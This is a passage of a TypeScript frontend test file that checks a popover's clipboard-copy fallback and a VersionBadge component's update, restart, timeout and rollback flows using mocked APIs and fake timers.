      const currentDialog = screen.queryByRole('dialog');
      samples.push({
        isTextarea: active instanceof HTMLTextAreaElement,
        inDialog: Boolean(currentDialog && active && currentDialog.contains(active)),
        connected: Boolean(active?.isConnected),
        value: active instanceof HTMLTextAreaElement ? active.value : null,
        selection: active instanceof HTMLTextAreaElement ? [active.selectionStart, active.selectionEnd] : null,
      });
      return execResults.shift() ?? false;
    });
    const writeText = vi.fn<(text: string) => Promise<void>>()
      .mockResolvedValueOnce(undefined)
      .mockRejectedValueOnce(new Error('NotAllowedError'))
      .mockRejectedValueOnce(new Error('NotAllowedError'));

    await withPopoverClipboardSetup(writeText, execCommand, async ({ user, chip, dialog, copyButton, outsideButton, setClipboards }) => {
      // 1. Native clipboard succeeds: stays open with Copied feedback and focus.
      await user.click(copyButton);
      expect(await screen.findByRole('button', { name: i18n.t('common.copied') })).toBe(copyButton);
      expect(writeText).toHaveBeenCalledTimes(1);
      expect(writeText).toHaveBeenLastCalledWith(posixCommand);
      expect(samples).toHaveLength(0);
      expect(screen.getByRole('dialog')).toBe(dialog);
      expect(document.activeElement).toBe(copyButton);

      // 2. Native rejects + fallback returns false: stays open, shows inline copyFailed, restores Copy label & focus.
      await user.click(copyButton);
      expect(await screen.findByText(i18n.t('common.copyFailed'))).toBeTruthy();
      expect(screen.getByRole('button', { name: i18n.t('common.copy') })).toBe(copyButton);
      expect(samples).toHaveLength(1);
      expect(samples[0]).toEqual(expectedSample);
      expect(screen.getByRole('dialog')).toBe(dialog);
      expect(document.activeElement).toBe(copyButton);
      expect(document.querySelector('textarea')).toBeNull();

      // 3. Native rejects + fallback succeeds with real button focus: stays open with Copied visible and focus restored.
      await user.click(copyButton);
      expect(await screen.findByRole('button', { name: i18n.t('common.copied') })).toBe(copyButton);
      expect(screen.queryByText(i18n.t('common.copyFailed'))).toBeNull();
      expect(samples).toHaveLength(2);
      expect(samples[1]).toEqual(expectedSample);
      expect(screen.getByRole('dialog')).toBe(dialog);
      expect(document.activeElement).toBe(copyButton);
      expect(document.querySelector('textarea')).toBeNull();

      // 4. Missing navigator.clipboard + unfocused mouse click (Safari): stays open, shows Copied, preserves DOM selection.
      await user.click(screen.getByRole('button', { name: i18n.t('common.close') }));
      expect(screen.queryByRole('dialog')).toBeNull();
      await user.click(chip);
      const reopenedDialog = await screen.findByRole('dialog');
      const reopenedCopy = await screen.findByRole('button', { name: i18n.t('common.copy') });
      setClipboards(null);
      (document.activeElement as HTMLElement | null)?.blur();
      expect(document.activeElement).toBe(document.body);
      const commandEl = screen.getByRole('alert').querySelector('code')!;
      const range = document.createRange();
      range.selectNodeContents(commandEl);
      const selection = window.getSelection()!;
      selection.removeAllRanges();
      selection.addRange(range);

      fireEvent.click(reopenedCopy);
      expect(await screen.findByRole('button', { name: i18n.t('common.copied') })).toBe(reopenedCopy);
      expect(samples).toHaveLength(3);
      expect(samples[2]).toEqual(expectedSample);
      expect(screen.getByRole('dialog')).toBe(reopenedDialog);
      expect(window.getSelection()?.toString()).toBe(posixCommand);
      expect(document.querySelector('textarea')).toBeNull();

      // 5. Missing navigator.clipboard + keyboard trigger (Enter): stays open, shows Copied, restores button focus.
      await user.click(screen.getByRole('button', { name: i18n.t('common.close') }));
      expect(screen.queryByRole('dialog')).toBeNull();
      await user.click(chip);
      const keyboardDialog = await screen.findByRole('dialog');
      const keyboardCopy = await screen.findByRole('button', { name: i18n.t('common.copy') });
      keyboardCopy.focus();
      await user.keyboard('{Enter}');
      expect(await screen.findByRole('button', { name: i18n.t('common.copied') })).toBe(keyboardCopy);
      expect(samples).toHaveLength(4);
      expect(samples[3]).toEqual(expectedSample);
      expect(screen.getByRole('dialog')).toBe(keyboardDialog);
      expect(document.activeElement).toBe(keyboardCopy);
      expect(document.querySelector('textarea')).toBeNull();

      // 6. Outside click still dismisses the Radix Popover normally.
      await user.click(outsideButton);
      await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    });
  });

  it('skips fallback and preserves current focus if the panel unmounts while awaiting native clipboard rejection', async () => {
    const pendingWrite: { reject: ((reason: Error) => void) | null } = { reject: null };
    const writeText = vi.fn<(text: string) => Promise<void>>(
      () => new Promise((_resolve, reject) => { pendingWrite.reject = reject; }),
    );
    const execCommand = vi.fn<(commandId: string) => boolean>(() => true);

    await withPopoverClipboardSetup(writeText, execCommand, async ({ user, copyButton, outsideButton }) => {
      const commandBox = screen.getByRole('alert').querySelector('code')!.parentElement!;
      await user.click(copyButton);
      expect(writeText).toHaveBeenCalledTimes(1);

      // Dismiss panel and focus another control while native writeText is still pending.
      await user.click(outsideButton);
      await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
      expect(commandBox.isConnected).toBe(false);
      expect(document.activeElement).toBe(outsideButton);

      // Reject native writeText after unmount: must not trigger fallback, steal focus, or leave a textarea.
      expect(pendingWrite.reject).toBeTypeOf('function');
      pendingWrite.reject!(new Error('NotAllowedError'));
      await act(async () => { await new Promise((resolve) => setTimeout(resolve, 0)); });
      expect(execCommand).not.toHaveBeenCalled();
      expect(document.activeElement).toBe(outsideButton);
      expect(commandBox.querySelector('textarea')).toBeNull();
      expect(document.querySelector('textarea')).toBeNull();
    });
  });
});

describe('program layer updates in VersionBadge', () => {
  const ready = {
    name: '7305-ecea7b1e0362',
    version: '3.3.0rc11.post7305',
    touches: ['vault', 'sign-in'] as ('vault' | 'sign-in')[],
    changes: 4,
  };

  it('formats active layer in the version chip without version skew, sends POST /api/update/program, waits past 2 min while host answers changing, and reloads on new current', async () => {
    vi.useFakeTimers();
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });

    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return {
          phase: 'current',
          latest: null,
          channel: 'test',
          prereleases: true,
          skippedVersion: null,
          interactive: false,
          hostActions: ['check', 'prereleases', 'auto_update', 'install'],
        };
      }
      if (command === 'plugin:event|listen') return 1;
      return undefined;
    });

    const initial: VersionInfo = {
      current: '3.3.0rc11.post7301',
      latest: null,
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0-rc.11',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      program_layer: {
        active: '7301-aaaa11112222',
        sealed_version: '3.3.0rc11',
        ready,
        left: null,
        change: null,
      },
    };
    api.getVersion.mockResolvedValue(initial);
    renderInShell('3.3.0-rc.11', '3.3.0rc11.post7301', null, true, initial);

    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    const chip = document.querySelector<HTMLButtonElement>('[data-version-chip]')!;
    expect(chip.textContent).toContain('3.3.0rc11 · 7301');
    // No version skew tooltip because sealed_version matches shellVersion.
    expect(chip.title).not.toContain('3.3.0-rc.11');
    expect(chip.title).toContain('3.3.0rc11 · 7301');

    fireEvent.click(chip);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });

    // Host answers `change: "changing"` for 2.5 minutes (e.g. fetching engine), then drops for 4s, then returns on 7305.
    const changing: VersionInfo = { ...initial, program_layer: { ...initial.program_layer!, change: 'changing' } };
    const switched: VersionInfo = {
      ...initial,
      current: '3.3.0rc11.post7305',
      program_layer: {
        active: ready.name,
        sealed_version: '3.3.0rc11',
        ready: null,
        left: null,
        change: null,
      },
    };
    api.getVersion.mockResolvedValue(changing);

    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(api.requestProgramUpdate).toHaveBeenCalledExactlyOnceWith(ready.name);
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_install', expect.anything());
    expect(screen.getByText(i18n.t('update.status.restarting'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();

    // 150 s while answering `changing`: still restarting, never times out.
    await act(async () => { await vi.advanceTimersByTimeAsync(150_000); });
    expect(screen.getByText(i18n.t('update.status.restarting'))).toBeTruthy();
    expect(reload).not.toHaveBeenCalled();

    // Brief 4 s outage while service restarts, then answers with 7305.
    api.getVersion.mockRejectedValueOnce(new TypeError('Failed to fetch')).mockRejectedValueOnce(new TypeError('Failed to fetch'));
    await act(async () => { await vi.advanceTimersByTimeAsync(4_000); });
    expect(screen.getByText(i18n.t('update.status.restarting'))).toBeTruthy();

    api.getVersion.mockResolvedValue(switched);
    await act(async () => { await vi.advanceTimersByTimeAsync(2_000); });
    expect(screen.getByText(i18n.t('update.status.updatedTo', { version: '3.3.0rc11 · 7305' }))).toBeTruthy();
    expect(reload).toHaveBeenCalledOnce();
  });

  it('shows the active layer version in the browser chip and panel instead of desktop_version', async () => {
    vi.useFakeTimers();
    const running: VersionInfo = {
      current: '3.3.0rc11.post7301',
      latest: null,
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0rc11',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      program_layer: {
        active: '7301-aaaa11112222',
        sealed_version: '3.3.0rc11',
        ready: null,
        left: null,
        change: null,
      },
    };
    api.getVersion.mockResolvedValue(running);
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    const chip = document.querySelector<HTMLButtonElement>('[data-version-chip]')!;
    expect(chip.textContent).toContain('3.3.0rc11 · 7301');

    fireEvent.click(chip);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.getByText('3.3.0rc11 · 7301')).toBeTruthy();
    expect(screen.getByText(i18n.t('update.status.current'))).toBeTruthy();
  });

  it('handles refusal, change=failed, 2-minute outage timeout, post-restart left, and non-manager hiding', async () => {
    vi.useFakeTimers();
    const base: VersionInfo = {
      current: '3.3.0rc11',
      latest: null,
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0rc11',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      program_layer: {
        active: null,
        sealed_version: '3.3.0rc11',
        ready,
        left: null,
        change: null,
      },
    };

    // Non-manager sees no Update button.
    authorization.capabilities.can_manage_instance = false;
    api.getVersion.mockResolvedValue(base);
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    cleanup();

    // Refusal `no_update_available` -> gone.
    authorization.capabilities.can_manage_instance = true;
    api.requestProgramUpdate.mockResolvedValueOnce({ ok: false, error: 'no_update_available' });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(screen.getByText(i18n.t('update.failure.gone.title'))).toBeTruthy();
    cleanup();

    // `change === "failed"` after press -> "The update didn't finish".
    api.getVersion.mockResolvedValue(base);
    api.requestProgramUpdate.mockResolvedValueOnce({ ok: true, restart: {} });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    api.getVersion.mockResolvedValue({ ...base, program_layer: { ...base.program_layer!, change: 'failed' } });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    await act(async () => { await vi.advanceTimersByTimeAsync(2_000); });
    expect(screen.getByText(i18n.t('update.failure.failed.title'))).toBeTruthy();
    cleanup();

    // No answer for 2 minutes -> "The update didn't finish".
    api.getVersion.mockResolvedValue(base);
    api.requestProgramUpdate.mockResolvedValueOnce({ ok: true, restart: {} });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    api.getVersion.mockRejectedValue(new TypeError('Failed to fetch'));
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    await act(async () => { await vi.advanceTimersByTimeAsync(2_000 + 120_000); });
    expect(screen.getByText(i18n.t('update.failure.failed.title'))).toBeTruthy();
    cleanup();

    // Post-restart rollback arrives as new `left` with `change: null` -> shows gold rollback note.
    api.getVersion.mockResolvedValue(base);
    api.requestProgramUpdate.mockResolvedValueOnce({ ok: true, restart: {} });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    api.getVersion.mockResolvedValue({
      ...base,
      program_layer: {
        active: null,
        sealed_version: '3.3.0rc11',
        ready: null,
        left: { version: ready.version, why: 'failed' },
        change: null,
      },
    });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    await act(async () => { await vi.advanceTimersByTimeAsync(2_000); });
    expect(screen.getByText(i18n.t('update.status.layerFailed', { version: '3.3.0rc11 · 7305' }))).toBeTruthy();
  });

  it('settles a completed app remote_request against sealed_version while running a layer (finding 1)', async () => {
    vi.useFakeTimers();
    const withLayer: VersionInfo = {
      current: '3.3.0rc12.post7400',
      latest: '3.3.0rc12',
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0rc12',
      checked_at: '2026-12-31T10:10:00Z',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      remote_request: {
        request_id: 'req-1',
        target: '3.3.0-rc.12',
        phase: 'completed',
        progress: null,
        error_code: null,
        updated_at: '2026-12-31T10:00:00Z',
      },
      program_layer: {
        active: '7400-aaaa11112222',
        sealed_version: '3.3.0rc12',
        ready: null,
        left: null,
        change: null,
      },
    };
    api.getVersion.mockResolvedValue(withLayer);
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.queryByText(i18n.t('update.status.verifying'))).toBeNull();
    expect(screen.getByText(i18n.t('update.status.current'))).toBeTruthy();
    expect(screen.getByText('3.3.0rc12 · 7400')).toBeTruthy();
  });

  it('ends on timeout when cut while last answer said change=changing, unlocks Check, and recovers via idle poll (finding 2)', async () => {
    vi.useFakeTimers();
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });

    const base: VersionInfo = {
      current: '3.3.0rc11',
      latest: null,
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0rc11',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      program_layer: {
        active: null,
        sealed_version: '3.3.0rc11',
        ready,
        left: null,
        change: null,
      },
    };
    const changing: VersionInfo = { ...base, program_layer: { ...base.program_layer!, change: 'changing' } };

    // Pressing page: host answers `changing` once, then drops for >2 minutes -> shows failure, Check enabled, idle poll recovers.
    api.getVersion.mockResolvedValue(base);
    api.requestProgramUpdate.mockResolvedValueOnce({ ok: true, restart: {} });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });

    api.getVersion.mockResolvedValueOnce(changing).mockRejectedValue(new TypeError('Failed to fetch'));
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    // First poll at 2s receives `change: "changing"`; second poll at 4s fails and starts the 2-minute outage window.
    await act(async () => { await vi.advanceTimersByTimeAsync(4_000 + 120_000); });
    expect(screen.getByText(i18n.t('update.failure.failed.title'))).toBeTruthy();
    const checkBtn = screen.getByRole('button', { name: i18n.t('update.action.check') }) as HTMLButtonElement;
    expect(checkBtn.disabled).toBe(false);

    // Connection returns later: foreground idle poll (15s) discovers the new program and reloads.
    api.getVersion.mockResolvedValue({
      ...base,
      current: '3.3.0rc11.post7305',
      program_layer: { active: ready.name, sealed_version: '3.3.0rc11', ready: null, left: null, change: null },
    });
    await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
    expect(reload).toHaveBeenCalledOnce();
    cleanup();

    // Observing page (did not press): saw `changing`, then cut for >2 minutes -> shows failure, Check enabled, idle poll recovers.
    reload.mockClear();
    api.getVersion.mockResolvedValueOnce(changing).mockRejectedValue(new TypeError('Failed to fetch'));
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();
    await act(async () => { await vi.advanceTimersByTimeAsync(3_000 + 120_000); });
    expect(screen.getByText(i18n.t('update.failure.failed.title'))).toBeTruthy();
    expect((screen.getByRole('button', { name: i18n.t('update.action.check') }) as HTMLButtonElement).disabled).toBe(false);

    api.getVersion.mockResolvedValue({
      ...base,
      program_layer: { active: null, sealed_version: '3.3.0rc11', ready: null, left: { version: ready.version, why: 'failed' }, change: null },
    });
    await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
    expect(screen.getByText(i18n.t('update.status.layerFailed', { version: '3.3.0rc11 · 7305' }))).toBeTruthy();
  });

  it('keeps button and text aligned across check-failed, app update-failed, and awaiting_host localRemoteRequest (findings 3 & 5)', async () => {
    vi.useFakeTimers();
    const base: VersionInfo = {
      current: '3.3.0rc11',
      latest: '3.3.0rc12',
      has_update: true,
      error: null,
      managed_by: 'desktop',
      phase: 'available',
      desktop_version: '3.3.0rc11',
      checked_at: '2026-12-31T10:00:00Z',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      program_layer: {
        active: null,
        sealed_version: '3.3.0rc11',
        ready,
        left: null,
        change: null,
      },
    };

    // (a) Browser check-failed does NOT hide ready layer; Update installs the layer.
    api.getVersion.mockResolvedValue({
      ...base,
      control_request: {
        request_id: 'ctrl-1',
        action: 'check',
        enabled: null,
        phase: 'failed',
        error_code: 'desktop_shell_unavailable',
        updated_at: '2026-12-31T10:05:00Z',
      },
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.getByRole('link', { name: /3\.3\.0rc11 · 7305/ })).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(api.requestProgramUpdate).toHaveBeenCalledExactlyOnceWith(ready.name);
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
    cleanup();

    // (b) Browser app update-failed (declined) stands before ready layer; Retry sends app update.
    api.requestProgramUpdate.mockClear();
    api.getVersion.mockResolvedValue({
      ...base,
      remote_request: {
        request_id: 'req-1',
        target: '3.3.0rc12',
        phase: 'declined',
        progress: null,
        error_code: null,
        updated_at: '2026-12-31T10:05:00Z',
      },
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.getByText(i18n.t('update.failure.declined.title'))).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.retry') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(api.requestDesktopUpdate).toHaveBeenCalledExactlyOnceWith('3.3.0rc12', { confirmInterrupt: true });
    expect(api.requestProgramUpdate).not.toHaveBeenCalled();
    cleanup();

    // (c) Desktop app waiting for host approval (`localRemoteRequest`): text, Update, and Ignore all speak of the app.
    api.requestProgramUpdate.mockClear();
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return {
          phase: 'available',
          latest: '3.3.0-rc.12',
          channel: 'test',
          prereleases: true,
          skippedVersion: null,
          interactive: true,
          remoteRequest: {
            requestId: 'req-2',
            target: '3.3.0-rc.12',
            phase: 'awaiting_host',
            progress: null,
            errorCode: null,
            updatedAt: '2026-12-31T10:05:00Z',
          },
          hostActions: ['check', 'prereleases', 'auto_update', 'install'],
        };
      }
      if (command === 'plugin:event|listen') return 1;
      return undefined;
    });
    const newerLayer = { ...ready, name: '7400-ecea7b1e0362', version: '3.3.0rc12.post7400' };
    const hostInfo: VersionInfo = {
      ...base,
      program_layer: { active: null, sealed_version: '3.3.0rc11', ready: newerLayer, left: null, change: null },
    };
    api.getVersion.mockResolvedValue(hostInfo);
    renderInShell('3.3.0-rc.11', '3.3.0rc11', '3.3.0-rc.12', true, hostInfo);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.getByRole('button', { name: i18n.t('dashboard.desktopRemoteUpdateIgnore') })).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_install', { targetVersion: '3.3.0-rc.12' });
    expect(api.requestProgramUpdate).not.toHaveBeenCalled();
  });

  it('waits on a lost POST answer (502/cut) and drops update_in_progress on the first non-changing read (findings 6a & 6b)', async () => {
    vi.useFakeTimers();
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });
    const base: VersionInfo = {
      current: '3.3.0rc11',
      latest: null,
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0rc11',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      program_layer: { active: null, sealed_version: '3.3.0rc11', ready, left: null, change: null },
    };

    // 6a: POST throws 502 (code: null) -> enters waiting (Restarting), then switches and reloads when host answers new current.
    api.getVersion.mockResolvedValue(base);
    api.requestProgramUpdate.mockRejectedValueOnce(new ApiError('Bad Gateway', 502, null));
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });

    api.getVersion.mockResolvedValue({
      ...base,
      current: '3.3.0rc11.post7305',
      program_layer: { active: ready.name, sealed_version: '3.3.0rc11', ready: null, left: null, change: null },
    });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();
    await act(async () => { await vi.advanceTimersByTimeAsync(2_000); });
    expect(reload).toHaveBeenCalledOnce();
    cleanup();

    // 6b: update_in_progress from a second tab -> follows changing, then drops busy error on first non-changing read to show `left`.
    api.getVersion.mockResolvedValueOnce(base);
    api.requestProgramUpdate.mockResolvedValueOnce({ ok: false, error: 'update_in_progress' });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });

    const changing: VersionInfo = { ...base, program_layer: { ...base.program_layer!, change: 'changing' } };
    const failedLeft: VersionInfo = {
      ...base,
      program_layer: { active: null, sealed_version: '3.3.0rc11', ready: null, left: { version: ready.version, why: 'failed' }, change: null },
    };
    api.getVersion.mockResolvedValueOnce(changing).mockResolvedValue(failedLeft);
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();

    await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
    expect(screen.queryByText(i18n.t('update.failure.busy.title'))).toBeNull();
    expect(screen.getByText(i18n.t('update.status.layerFailed', { version: '3.3.0rc11 · 7305' }))).toBeTruthy();
  });

  it('shows Restarting on another open page when program_layer.change === changing and reloads when current changes', async () => {
    vi.useFakeTimers();
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });

    const changing: VersionInfo = {
      current: '3.3.0rc11',
      latest: null,
      has_update: false,
      error: null,
      managed_by: 'desktop',
      phase: 'current',
      desktop_version: '3.3.0rc11',
      prereleases: true,
      auto_update: false,
      host_actions: ['check', 'prereleases', 'auto_update', 'install'],
      program_layer: {
        active: null,
        sealed_version: '3.3.0rc11',
        ready,
        left: null,
        change: 'changing',
      },
    };
    api.getVersion.mockResolvedValue(changing);
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    fireEvent.click(document.querySelector<HTMLButtonElement>('[data-version-chip]')!);
    await act(async () => { await vi.advanceTimersByTimeAsync(10); });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();

    api.getVersion.mockResolvedValue({
      ...changing,
      current: '3.3.0rc11.post7305',
      program_layer: { active: ready.name, sealed_version: '3.3.0rc11', ready: null, left: null, change: null },
    });
    await act(async () => { await vi.advanceTimersByTimeAsync(3_000); });
    expect(reload).toHaveBeenCalledOnce();
  });
});
